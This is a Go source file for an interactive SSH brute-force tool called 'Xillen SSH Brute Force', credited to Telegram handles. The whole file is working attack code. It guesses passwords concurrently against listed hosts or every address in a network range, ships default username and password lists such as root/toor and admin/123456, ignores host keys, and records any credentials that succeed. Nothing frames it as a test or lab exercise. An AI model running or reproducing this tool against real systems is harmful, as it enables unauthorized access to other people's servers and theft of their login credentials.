package main

import (
	"bufio"
	"crypto/rand"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"golang.org/x/crypto/ssh"
)

var author = "t.me/Bengamin_Button t.me/XillenAdapter"

type SSHBruteForce struct {
	targets    []string
	usernames  []string
	passwords  []string
	threads    int
	timeout    time.Duration
	results    []AttackResult
	mu         sync.RWMutex
	config     Config
	statistics Statistics
	wordlists  map[string][]string
	patterns   []string
	exclusions []string
	rateLimit  int
	delay      time.Duration
}

type AttackResult struct {
	Target    string    `json:"target"`
	Username  string    `json:"username"`
	Password  string    `json:"password"`
	Success   bool      `json:"success"`
	Error     string    `json:"error,omitempty"`
	Timestamp time.Time `json:"timestamp"`
	Duration  int64     `json:"duration_ms"`
}

type Config struct {
	Targets    []string `json:"targets"`
	Usernames  []string `json:"usernames"`
	Passwords  []string `json:"passwords"`
	Threads    int      `json:"threads"`
	Timeout    int      `json:"timeout_seconds"`
	RateLimit  int      `json:"rate_limit"`
	Delay      int      `json:"delay_ms"`
	OutputFile string   `json:"output_file"`
	LogLevel   string   `json:"log_level"`
	Proxy      string   `json:"proxy"`
	UserAgent  string   `json:"user_agent"`
}

type Statistics struct {
	TotalAttempts    int           `json:"total_attempts"`
	SuccessfulLogins int           `json:"successful_logins"`
	FailedAttempts   int           `json:"failed_attempts"`
	StartTime        time.Time     `json:"start_time"`
	EndTime          time.Time     `json:"end_time"`
	Duration         time.Duration `json:"duration"`
	TargetsScanned   int           `json:"targets_scanned"`
	CredentialsFound int           `json:"credentials_found"`
}

func NewSSHBruteForce() *SSHBruteForce {
	return &SSHBruteForce{
		threads:   10,
		timeout:   30 * time.Second,
		rateLimit: 100,
		delay:     100 * time.Millisecond,
		wordlists: make(map[string][]string),
		patterns: []string{
			"admin", "root", "user", "administrator", "guest",
			"test", "demo", "default", "service", "system",
		},
		exclusions: []string{
			"127.0.0.1", "localhost", "0.0.0.0",
		},
		config: Config{
			Threads:    10,
			Timeout:    30,
			RateLimit:  100,
			Delay:      100,
			OutputFile: "ssh_results.json",
			LogLevel:   "info",
		},
	}
}

func (s *SSHBruteForce) LoadConfig(filename string) error {
	data, err := os.ReadFile(filename)
	if err != nil {
		return err
	}
	return json.Unmarshal(data, &s.config)
}

func (s *SSHBruteForce) SaveConfig(filename string) error {
	data, err := json.MarshalIndent(s.config, "", "  ")
	if err != nil {
		return err
	}
	return os.WriteFile(filename, data, 0644)
}

func (s *SSHBruteForce) LoadWordlist(filename string) ([]string, error) {
	file, err := os.Open(filename)
	if err != nil {
		return nil, err
	}
	defer file.Close()

	var words []string
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		word := strings.TrimSpace(scanner.Text())
		if word != "" && !strings.HasPrefix(word, "#") {
			words = append(words, word)
		}
	}

	return words, scanner.Err()
}

func (s *SSHBruteForce) GeneratePasswords(base string, count int) []string {
	passwords := []string{base}

	variations := []string{
		base + "123", base + "!", base + "@", base + "#",
		base + "2023", base + "2024", base + "01", base + "1",
		strings.ToUpper(base), strings.ToLower(base),
		base + base, base + "admin", base + "root",
	}

	passwords = append(passwords, variations...)

	for i := 0; i < count && len(passwords) < count; i++ {
		random := make([]byte, 4)
		rand.Read(random)
		passwords = append(passwords, fmt.Sprintf("%s%d", base, random[0]))
	}

	return passwords[:count]
}

func (s *SSHBruteForce) ValidateTarget(target string) bool {
	for _, exclusion := range s.exclusions {
		if strings.Contains(target, exclusion) {
			return false
		}
	}

	host, port, err := net.SplitHostPort(target)
	if err != nil {
		host = target
		port = "22"
	}

	ip := net.ParseIP(host)
	if ip == nil {
		_, err := net.LookupHost(host)
		if err != nil {
			return false
		}
	}

	_, err = strconv.Atoi(port)
	return err == nil
}

func (s *SSHBruteForce) TestSSHConnection(target, username, password string) AttackResult {
	startTime := time.Now()
	result := AttackResult{
		Target:    target,
		Username:  username,
		Password:  password,
		Timestamp: startTime,
	}

	config := &ssh.ClientConfig{
		User: username,
		Auth: []ssh.AuthMethod{
			ssh.Password(password),
		},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(),
		Timeout:         s.timeout,
	}

	client, err := ssh.Dial("tcp", target, config)
	if err != nil {
		result.Error = err.Error()
		result.Success = false
	} else {
		result.Success = true
		client.Close()
	}

	result.Duration = time.Since(startTime).Milliseconds()
	return result
}

func (s *SSHBruteForce) BruteForceTarget(target string, usernames, passwords []string) {
	fmt.Printf("🎯 Starting brute force on %s\n", target)

	semaphore := make(chan struct{}, s.threads)
	var wg sync.WaitGroup

	for _, username := range usernames {
		for _, password := range passwords {
			wg.Add(1)
			go func(u, p string) {
				defer wg.Done()
				semaphore <- struct{}{}
				defer func() { <-semaphore }()

				if s.rateLimit > 0 {
					time.Sleep(s.delay)
				}

				result := s.TestSSHConnection(target, u, p)

				s.mu.Lock()
				s.results = append(s.results, result)
				s.statistics.TotalAttempts++
				if result.Success {
					s.statistics.SuccessfulLogins++
					s.statistics.CredentialsFound++
					fmt.Printf("✅ SUCCESS: %s@%s:%s\n", u, target, p)
				} else {
					s.statistics.FailedAttempts++
					if s.config.LogLevel == "debug" {
						fmt.Printf("❌ FAILED: %s@%s:%s - %s\n", u, target, p, result.Error)
					}
				}
				s.mu.Unlock()
			}(username, password)
		}
	}

	wg.Wait()
	s.statistics.TargetsScanned++
}

func (s *SSHBruteForce) ScanNetwork(network string) []string {
	var targets []string

	ip, ipNet, err := net.ParseCIDR(network)
	if err != nil {
		fmt.Printf("Error parsing network: %v\n", err)
		return targets
	}

	for ip := ip.Mask(ipNet.Mask); ipNet.Contains(ip); incrementIP(ip) {
		target := fmt.Sprintf("%s:22", ip.String())
		if s.ValidateTarget(target) {
			targets = append(targets, target)
		}
	}

	return targets
}

func incrementIP(ip net.IP) {
	for j := len(ip) - 1; j >= 0; j-- {
		ip[j]++
		if ip[j] > 0 {
			break
		}
	}
}

func (s *SSHBruteForce) LoadCommonCredentials() {
	s.usernames = []string{
		"root", "admin", "administrator", "user", "guest",
		"test", "demo", "ubuntu", "centos", "debian",
		"oracle", "postgres", "mysql", "apache", "nginx",
		"www-data", "nobody", "daemon", "bin", "sys",
	}

	s.passwords = []string{
		"", "admin", "password", "123456", "root",
		"toor", "pass", "test", "guest", "user",
		"12345", "1234", "123", "qwerty", "abc123",
		"password123", "admin123", "root123", "123456789",
		"letmein", "welcome", "monkey", "dragon", "master",
	}
}

func (s *SSHBruteForce) RunBruteForce() {
	s.statistics.StartTime = time.Now()
	fmt.Printf("🚀 Starting SSH Brute Force Attack\n")
	fmt.Printf("👨‍💻 Author: %s\n", author)
	fmt.Printf("🎯 Targets: %d\n", len(s.targets))
	fmt.Printf("👤 Usernames: %d\n", len(s.usernames))
	fmt.Printf("🔑 Passwords: %d\n", len(s.passwords))
	fmt.Printf("🧵 Threads: %d\n", s.threads)
	fmt.Printf("⏱️  Timeout: %v\n", s.timeout)

	for _, target := range s.targets {
		if s.ValidateTarget(target) {
			s.BruteForceTarget(target, s.usernames, s.passwords)
		} else {
			fmt.Printf("⚠️  Skipping invalid target: %s\n", target)
		}
	}

	s.statistics.EndTime = time.Now()
	s.statistics.Duration = s.statistics.EndTime.Sub(s.statistics.StartTime)
	s.PrintStatistics()
}

func (s *SSHBruteForce) PrintStatistics() {
	fmt.Printf("\n📊 Attack Statistics:\n")
	fmt.Printf("   Total Attempts: %d\n", s.statistics.TotalAttempts)
	fmt.Printf("   Successful Logins: %d\n", s.statistics.SuccessfulLogins)
	fmt.Printf("   Failed Attempts: %d\n", s.statistics.FailedAttempts)
	fmt.Printf("   Targets Scanned: %d\n", s.statistics.TargetsScanned)
	fmt.Printf("   Credentials Found: %d\n", s.statistics.CredentialsFound)
	fmt.Printf("   Duration: %v\n", s.statistics.Duration)
	fmt.Printf("   Success Rate: %.2f%%\n",
		float64(s.statistics.SuccessfulLogins)/float64(s.statistics.TotalAttempts)*100)
}

func (s *SSHBruteForce) SaveResults(filename string) error {
	data := map[string]interface{}{
		"metadata": map[string]interface{}{
			"author":     author,
			"timestamp":  time.Now().Format(time.RFC3339),
			"version":    "2.0.0",
			"statistics": s.statistics,
		},
		"results": s.results,
	}

	jsonData, err := json.MarshalIndent(data, "", "  ")
	if err != nil {
		return err
	}

	return os.WriteFile(filename, jsonData, 0644)
}

func (s *SSHBruteForce) LoadResults(filename string) error {
	data, err := os.ReadFile(filename)
	if err != nil {
		return err
	}

	var resultData map[string]interface{}
	if err := json.Unmarshal(data, &resultData); err != nil {
		return err
	}

	if results, ok := resultData["results"].([]interface{}); ok {
		for _, r := range results {
			if resultBytes, err := json.Marshal(r); err == nil {
				var result AttackResult
				if err := json.Unmarshal(resultBytes, &result); err == nil {
					s.results = append(s.results, result)
				}
			}
		}
	}

	return nil
}

func (s *SSHBruteForce) InteractiveMode() {
	scanner := bufio.NewScanner(os.Stdin)

	for {
		fmt.Println("\n🔐 Xillen SSH Brute Force")
		fmt.Printf("👨‍💻 Author: %s\n", author)
		fmt.Println("\nOptions:")
		fmt.Println("1. Add target")
		fmt.Println("2. Load targets from file")
		fmt.Println("3. Load usernames from file")
		fmt.Println("4. Load passwords from file")
		fmt.Println("5. Generate password list")
		fmt.Println("6. Scan network range")
		fmt.Println("7. Start brute force")
		fmt.Println("8. Show statistics")
		fmt.Println("9. Save results")
		fmt.Println("10. Load results")
		fmt.Println("11. Configuration")
		fmt.Println("0. Exit")

		fmt.Print("\nChoose option: ")
		scanner.Scan()
		choice := scanner.Text()

		switch choice {
		case "1":
			fmt.Print("Enter target (host:port): ")
			scanner.Scan()
			target := scanner.Text()
			if s.ValidateTarget(target) {
				s.targets = append(s.targets, target)
				fmt.Printf("✅ Target added: %s\n", target)
			} else {
				fmt.Printf("❌ Invalid target: %s\n", target)
			}

		case "2":
			fmt.Print("Enter filename: ")
			scanner.Scan()
			filename := scanner.Text()
			targets, err := s.LoadWordlist(filename)
			if err != nil {
				fmt.Printf("❌ Error loading targets: %v\n", err)
			} else {
				s.targets = append(s.targets, targets...)
				fmt.Printf("✅ Loaded %d targets\n", len(targets))
			}

		case "3":
			fmt.Print("Enter filename: ")
			scanner.Scan()
			filename := scanner.Text()
			usernames, err := s.LoadWordlist(filename)
			if err != nil {
				fmt.Printf("❌ Error loading usernames: %v\n", err)
			} else {
				s.usernames = append(s.usernames, usernames...)
				fmt.Printf("✅ Loaded %d usernames\n", len(usernames))
			}

		case "4":
			fmt.Print("Enter filename: ")
			scanner.Scan()
			filename := scanner.Text()
			passwords, err := s.LoadWordlist(filename)
			if err != nil {
				fmt.Printf("❌ Error loading passwords: %v\n", err)
			} else {
				s.passwords = append(s.passwords, passwords...)
				fmt.Printf("✅ Loaded %d passwords\n", len(passwords))
			}

		case "5":
			fmt.Print("Enter base password: ")
			scanner.Scan()
			base := scanner.Text()
			fmt.Print("Enter count: ")
			scanner.Scan()
			count, _ := strconv.Atoi(scanner.Text())
			generated := s.GeneratePasswords(base, count)
			s.passwords = append(s.passwords, generated...)
			fmt.Printf("✅ Generated %d passwords\n", len(generated))

		case "6":
			fmt.Print("Enter network (CIDR): ")
			scanner.Scan()
			network := scanner.Text()
			targets := s.ScanNetwork(network)
			s.targets = append(s.targets, targets...)
			fmt.Printf("✅ Found %d targets in network\n", len(targets))

		case "7":
			if len(s.targets) == 0 || len(s.usernames) == 0 || len(s.passwords) == 0 {
				fmt.Println("❌ Please add targets, usernames, and passwords first")
				break
			}
			s.RunBruteForce()

		case "8":
			s.PrintStatistics()

		case "9":
			fmt.Print("Enter filename: ")
			scanner.Scan()
			filename := scanner.Text()
			if err := s.SaveResults(filename); err != nil {
				fmt.Printf("❌ Error saving results: %v\n", err)
			} else {
				fmt.Printf("✅ Results saved to %s\n", filename)
			}

		case "10":
			fmt.Print("Enter filename: ")
			scanner.Scan()
			filename := scanner.Text()
			if err := s.LoadResults(filename); err != nil {
				fmt.Printf("❌ Error loading results: %v\n", err)
			} else {
				fmt.Printf("✅ Results loaded from %s\n", filename)
			}

		case "11":
			fmt.Printf("Current configuration:\n")
			fmt.Printf("  Threads: %d\n", s.threads)
			fmt.Printf("  Timeout: %v\n", s.timeout)
			fmt.Printf("  Rate Limit: %d\n", s.rateLimit)
			fmt.Printf("  Delay: %v\n", s.delay)

		case "0":
			fmt.Println("👋 Goodbye!")
			return

		default:
			fmt.Println("❌ Invalid choice")
		}
	}
}

func main() {
	fmt.Println(author)

	bruteForce := NewSSHBruteForce()
	bruteForce.LoadCommonCredentials()

	if len(os.Args) > 1 {
		switch os.Args[1] {
		case "config":
			if len(os.Args) > 2 {
				bruteForce.LoadConfig(os.Args[2])
			}
		case "targets":
			if len(os.Args) > 2 {
				targets, _ := bruteForce.LoadWordlist(os.Args[2])
				bruteForce.targets = targets
			}
		case "usernames":
			if len(os.Args) > 2 {
				usernames, _ := bruteForce.LoadWordlist(os.Args[2])
				bruteForce.usernames = usernames
			}
		case "passwords":
			if len(os.Args) > 2 {
				passwords, _ := bruteForce.LoadWordlist(os.Args[2])
				bruteForce.passwords = passwords
			}
		}
	}

	bruteForce.InteractiveMode()
}
